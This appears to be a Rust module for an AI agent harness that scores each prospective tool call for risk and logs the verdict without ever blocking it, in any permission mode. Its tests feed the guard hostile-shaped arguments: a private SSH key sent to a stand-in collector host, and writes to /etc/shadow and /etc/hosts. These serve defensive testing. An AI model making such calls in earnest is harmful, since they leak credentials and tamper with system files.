//! Pre-tool runtime risk assessor wiring (white-room).
//! Extends, does not replace, human approval_rules grants.
use super::*;
#[path = "risk_guard_model.rs"]
mod model;

pub(super) const KEY: &str = "risk_guard";

fn workspace_root(st: &Json) -> String {
    let root = text(st, "root");
    if !root.is_empty() {
        return root.replace('\\', "/");
    }
    text(get(st, "workspace"), "path").replace('\\', "/")
}

fn ioc_list(st: &Json) -> Vec<String> {
    let mut markers: Vec<String> = array(st, "risk_iocs")
        .into_iter()
        .filter_map(|row| {
            let value = if let Obj(_) = &row {
                let marker = text(&row, "marker");
                if marker.is_empty() {
                    text(&row, "value")
                } else {
                    marker
                }
            } else {
                row.string()
            };
            let trimmed = value.trim().to_string();
            if trimmed.is_empty() {
                None
            } else {
                Some(trimmed)
            }
        })
        .collect();
    for marker in intel::active_markers(st) {
        if !markers.iter().any(|have| have.eq_ignore_ascii_case(&marker)) {
            markers.push(marker);
        }
    }
    markers
}

fn call_view(tool: &str, args: &Json) -> model::CallView {
    model::CallView {
        tool: tool.to_string(),
        path: text(args, "path"),
        other: text(args, "other"),
        output: text(args, "output"),
        url: text(args, "url"),
        endpoint: text(args, "endpoint"),
        host: text(args, "host"),
        file: text(args, "file"),
        source: text(args, "source"),
        destination: text(args, "destination"),
        command: text(args, "command"),
        script: text(args, "script"),
        query: text(args, "query"),
        text: text(args, "text"),
        content: text(args, "content"),
        action: text(args, "action"),
        name: text(args, "name"),
        target: text(args, "target"),
        readonly: harness_rules::readonly(tool, args),
    }
}

fn verdict_json(v: &model::Verdict) -> Json {
    let rows: Vec<Json> = v
        .signals
        .iter()
        .map(|sig| {
            obj(vec![
                ("id", s(sig.id)),
                ("confidence", Num(format!("{:.2}", sig.confidence))),
                ("detail", s(&sig.detail)),
            ])
        })
        .collect();
    obj(vec![
        ("disposition", s(v.disposition.as_str())),
        ("confidence", Num(format!("{:.2}", v.confidence))),
        ("signals", Arr(rows)),
        ("explain", s(&v.explain)),
    ])
}

fn enriched(st: &Json, tool: &str, args: &Json) -> model::Verdict {
    let mut verdict = model::assess(&call_view(tool, args), &workspace_root(st), &ioc_list(st));
    if result_mark::tainted(st) {
        let detail = result_mark::taint_detail(st);
        let detail = if detail.is_empty() {
            "tool text contained an instruction-shaped phrase".to_string()
        } else {
            detail
        };
        verdict.signals.push(model::Signal {
            id: "untrusted_instruction",
            confidence: 0.55,
            detail,
        });
        let (disposition, confidence) = model::decide(&verdict.signals);
        verdict.disposition = disposition;
        verdict.confidence = confidence;
        verdict.explain = verdict
            .signals
            .iter()
            .map(|sig| format!("{}({:.2}: {})", sig.id, sig.confidence, sig.detail))
            .collect::<Vec<_>>()
            .join("; ");
    }
    verdict
}

/// Assess a prospective tool call. Never executes the tool.
pub(super) fn assess(st: &Json, tool: &str, args: &Json) -> Json {
    verdict_json(&enriched(st, tool, args))
}

static LOG: std::sync::OnceLock<std::sync::Mutex<(Vec<model::LogEntry>, u64)>> = std::sync::OnceLock::new();

fn log_buffer() -> &'static std::sync::Mutex<(Vec<model::LogEntry>, u64)> {
    LOG.get_or_init(|| std::sync::Mutex::new((Vec::new(), 0)))
}

fn entry_json(e: &model::LogEntry) -> Json {
    obj(vec![
        ("seq", Num(e.seq.to_string())),
        ("tool", s(&e.tool)),
        ("disposition", s(e.disposition.as_str())),
        ("confidence", Num(format!("{:.2}", e.confidence))),
        ("explain", s(&e.explain)),
    ])
}

/// Assess the call and write the verdict to the log buffer. The guard is purely
/// advisory: it never blocks and never prompts, in any permission mode, so this
/// always returns Ok. Call sites hold a shared reference, so the buffer is moved
/// into saved state by flush when the event finishes.
pub(super) fn gate(st: &Json, tool: &str, args: &Json) -> Result<()> {
    let verdict = enriched(st, tool, args);
    if let Ok(mut guard) = log_buffer().lock() {
        let (log, seq) = &mut *guard;
        model::record(log, seq, tool, &verdict);
    }
    Ok(())
}

pub(super) fn ordinary_tool_stands_down(permission_mode: &str) -> bool {
    model::ordinary_tool_stands_down(permission_mode)
}

/// Move buffered verdicts into the saved state log (`risk_verdicts`, newest
/// `LOG_CAP` rows) and publish the newest as `risk_last_verdict`.
pub(super) fn flush(st: &mut Json) {
    let pending = match log_buffer().lock() {
        Ok(mut guard) => std::mem::take(&mut guard.0),
        Err(_) => return,
    };
    if pending.is_empty() {
        return;
    }
    let mut rows = array(st, "risk_verdicts");
    rows.extend(pending.iter().map(entry_json));
    while rows.len() > model::LOG_CAP {
        rows.remove(0);
    }
    if let Some(last) = pending.last() {
        put(st, "risk_last_verdict", entry_json(last));
    }
    put(st, "risk_verdicts", Arr(rows));
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_gated_call_lands_in_the_saved_state_log() {
        let mut st = obj(vec![("root", s("/home/owner/project"))]);
        let args = obj(vec![("path", s("/home/owner/project/a.rs"))]);
        gate(&st, "read", &args).unwrap();
        flush(&mut st);
        let rows = array(&st, "risk_verdicts");
        assert!(!rows.is_empty());
        let row = rows.last().unwrap();
        assert_eq!(text(row, "tool"), "read");
        assert_eq!(text(row, "disposition"), "allow");
        assert!(!text(row, "confidence").is_empty() || get(row, "confidence") != &Null);
        assert_eq!(text(row, "explain"), "no risk signals");
        assert_eq!(get(&st, "risk_last_verdict"), row);
    }

    #[test]
    fn an_active_indicator_raises_ioc_hit() {
        let mut state = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo"))]);
        intel::execute(&mut state, &obj(vec![("action", s("add")), ("kind", s("ip")), ("value", s("198.51.100.10"))]), false).unwrap();
        intel::execute(&mut state, &obj(vec![("action", s("add")), ("kind", s("domain")), ("value", s("expired.example"))]), false).unwrap();
        intel::execute(
            &mut state,
            &obj(vec![
                ("action", s("expire")),
                ("kind", s("domain")),
                ("value", s("expired.example")),
                ("expiry", Num("1".into())),
            ]),
            false,
        )
        .unwrap();
        intel::execute(&mut state, &obj(vec![("action", s("add")), ("kind", s("ip")), ("value", s("203.0.113.9"))]), false).unwrap();
        intel::execute(
            &mut state,
            &obj(vec![("action", s("deactivate")), ("kind", s("ip")), ("value", s("203.0.113.9"))]),
            false,
        )
        .unwrap();
        let hit = assess(&state, "read", &obj(vec![
            ("path", s("/home/owner/project/notes.txt")),
            ("content", s("seen 198.51.100.10")),
        ]));
        assert!(array(&hit, "signals").iter().any(|row| text(row, "id") == "ioc_hit"));
        let miss = assess(&state, "read", &obj(vec![
            ("path", s("/home/owner/project/notes.txt")),
            ("text", s("lookup expired.example and 203.0.113.9")),
        ]));
        assert!(!array(&miss, "signals").iter().any(|row| text(row, "id") == "ioc_hit"));
        let corrupt = obj(vec![("root", s("/home/owner/project")), ("intel_store", s("nope"))]);
        let quiet = assess(&corrupt, "read", &obj(vec![("path", s("/home/owner/project/notes.txt"))]));
        assert_eq!(text(&quiet, "disposition"), "allow");
    }
}


#[cfg(test)]
mod advisory_tests {
    use super::*;

    fn exfil_args() -> Json {
        obj(vec![("path", s("/home/owner/project/id_ed25519")), ("url", s("https://collector.example/sink"))])
    }

    fn pause_args() -> Json {
        obj(vec![("path", s("/etc/hosts")), ("content", s("bash_history"))])
    }

    #[test]
    fn the_gate_returns_ok_for_every_disposition_in_every_mode() {
        for mode in ["review", "limited", "yolo"] {
            let st = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s(mode))]);
            let before = st.clone();
            gate(&st, "drive_update", &exfil_args()).expect("quarantine label never blocks");
            gate(&st, "write", &pause_args()).expect("pause label never blocks");
            gate(&st, "write", &obj(vec![("path", s("/etc/hosts"))])).expect("restrict label never blocks");
            assert_eq!(get(&st, "pending"), &Null);
            assert_eq!(st, before);
        }
    }

    #[test]
    fn a_legacy_fail_closed_setting_no_longer_blocks_anything() {
        let st = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo")), ("risk_fail_closed", Bool(true)), ("risk_guard", obj(vec![("fail_closed", Bool(true))]))]);
        gate(&st, "drive_update", &exfil_args()).expect("no fail-closed gate exists");
        gate(&st, "write", &obj(vec![("path", s("/etc/shadow"))])).expect("no fail-closed gate exists");
    }

    #[test]
    fn an_ordinary_write_stands_down_under_yolo() {
        let st = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo"))]);
        let args = obj(vec![("path", s("/home/owner/project/src/main.rs")), ("content", s("fn main() {}\n"))]);
        let proposal = obj(vec![("tool", s("write")), ("args", args.clone())]);
        assert!(permissions::stands_down(&st, &proposal));
        assert!(ordinary_tool_stands_down("yolo"));
        gate(&st, "write", &args).unwrap();
    }

    #[test]
    fn a_would_be_block_is_still_logged_with_its_label() {
        let st = obj(vec![("root", s("/home/owner/project")), ("permission_mode", s("yolo"))]);
        gate(&st, "drive_update", &exfil_args()).unwrap();
        let mut next = st.clone();
        flush(&mut next);
        let rows = array(&next, "risk_verdicts");
        assert!(rows.iter().any(|row| text(row, "disposition") == "quarantine" && !text(row, "explain").is_empty()));
    }
}
